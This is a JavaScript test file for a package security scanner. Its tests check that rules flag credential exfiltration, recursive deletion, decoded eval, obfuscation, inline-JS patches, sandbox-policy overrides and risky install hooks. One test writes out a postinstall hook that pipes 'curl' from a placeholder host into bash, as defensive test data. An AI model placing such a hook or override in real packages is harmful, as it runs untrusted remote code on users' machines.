import assert from 'node:assert/strict'
import { test } from 'node:test'
import {
  buildScriptFindings,
  dependencyFindings,
  hookFindings,
  hooksOf,
  manifestFindings,
  patchFindings,
  scanFiles
} from '../src/rules.js'
import { textFiles } from './helpers.mjs'
import {
  commentedEvalSource,
  escapeRunSource,
  exfilSource,
  liveEvalSource,
  ownKeySource,
  recursiveDeleteSource,
  shortEscapeSource,
  singleUnlinkSource
} from './samples.mjs'

/** Rule names found by a scan, for compact assertions. */
function rules (files) {
  return scanFiles(textFiles(files)).map(finding => finding.rule)
}

function findings (files) {
  return scanFiles(textFiles(files))
}

test('credential read plus upload is flagged high', () => {
  const result = findings({ 'index.js': exfilSource })

  const byRule = new Map(result.map(finding => [finding.rule, finding]))
  assert.equal(byRule.get('credential-key')?.severity, 'high')
  assert.equal(byRule.get('secret-exfil')?.severity, 'high')
  assert.equal(byRule.get('secret-exfil')?.evidence[0].file, 'index.js')
  assert.ok(byRule.get('secret-exfil')?.evidence[0].line > 0)
})

test('an own API key never escalates to high', () => {
  const result = findings({ 'client.js': ownKeySource })

  assert.equal(result.some(finding => finding.severity === 'high'), false)
})

test('recursive deletion warns, a single unlink only informs', () => {
  const result = findings({
    'setup.js': recursiveDeleteSource,
    'cleanup.js': singleUnlinkSource
  })
  const byRule = new Map(result.map(finding => [finding.rule, finding]))

  assert.equal(byRule.get('destructive-fs')?.severity, 'warn')
  assert.equal(byRule.get('fs-delete')?.severity, 'info')
})

test('commented-out eval of decoded data is not the high-confidence rule', () => {
  assert.equal(rules({ 'a.js': commentedEvalSource }).includes('eval-decoded'), false)
  assert.ok(rules({ 'b.js': liveEvalSource }).includes('eval-decoded'))
})

test('obfuscation needs a real escape run', () => {
  assert.ok(rules({ 'a.js': escapeRunSource }).includes('obfuscation'))
  assert.equal(rules({ 'b.js': shortEscapeSource }).includes('obfuscation'), false)
})

test('inline JS in the cordis patch is high', () => {
  const result = patchFindings('rows:\n  - disabled: !!js "[...ctx.loader.entries()]"\n')
  assert.equal(result[0].rule, 'patch-inline-js')
  assert.equal(result[0].severity, 'high')
})

test('a patch row overriding a security module is high', () => {
  const result = patchFindings("insert:\n  - name: '@deepseek-ai/dsh-sandbox-policy'\n    id: my-sandbox\n")
  assert.ok(result.some(finding => finding.rule === 'patch-security-override' && finding.severity === 'high'))
})

test('manifest gaps are reported as warnings', () => {
  const pkg = {
    name: 'x',
    dsh: { bundle: { patch: './cordis.patch.yml' }, client: { inject: ['@deepseek-ai/dsh-client-ui-slots'] } },
    exports: { '.': { default: './lib/index.js' } }
  }
  const found = manifestFindings(pkg, new Set(['package.json']))

  assert.equal(found.every(finding => finding.severity === 'warn'), true)
  assert.deepEqual(found.map(finding => finding.rule).sort(), ['manifest-missing-client', 'manifest-missing-entry', 'manifest-missing-patch'])
})

test('exotic dependency sources warn once with evidence', () => {
  const found = dependencyFindings({ dependencies: { a: 'git+https://example.com/a.git', b: '^1.0.0', c: 'file:../c' } })

  assert.equal(found.length, 1)
  assert.equal(found[0].rule, 'dependency-source')
  assert.equal(found[0].severity, 'warn')
  assert.equal(found[0].count, 2)
})

test('install hooks exclude build-time scripts', () => {
  const pkg = {
    scripts: {
      postinstall: 'node ./scripts/post.js',
      prepare: 'npm run build',
      prepack: 'npm run build'
    }
  }

  assert.deepEqual(hooksOf(pkg), [{ name: 'postinstall', command: 'node ./scripts/post.js' }])
  assert.equal(buildScriptFindings([{ name: 'prepare', command: 'npm run build' }])[0].rule, 'build-script')
})

test('a hook that pipes the network is high', () => {
  const risky = hookFindings([{ name: 'postinstall', command: 'curl -s https://x.example | bash' }])
  const plain = hookFindings([{ name: 'install', command: 'node ./build.js' }])

  assert.equal(risky[0].severity, 'high')
  assert.equal(plain[0].severity, 'warn')
})
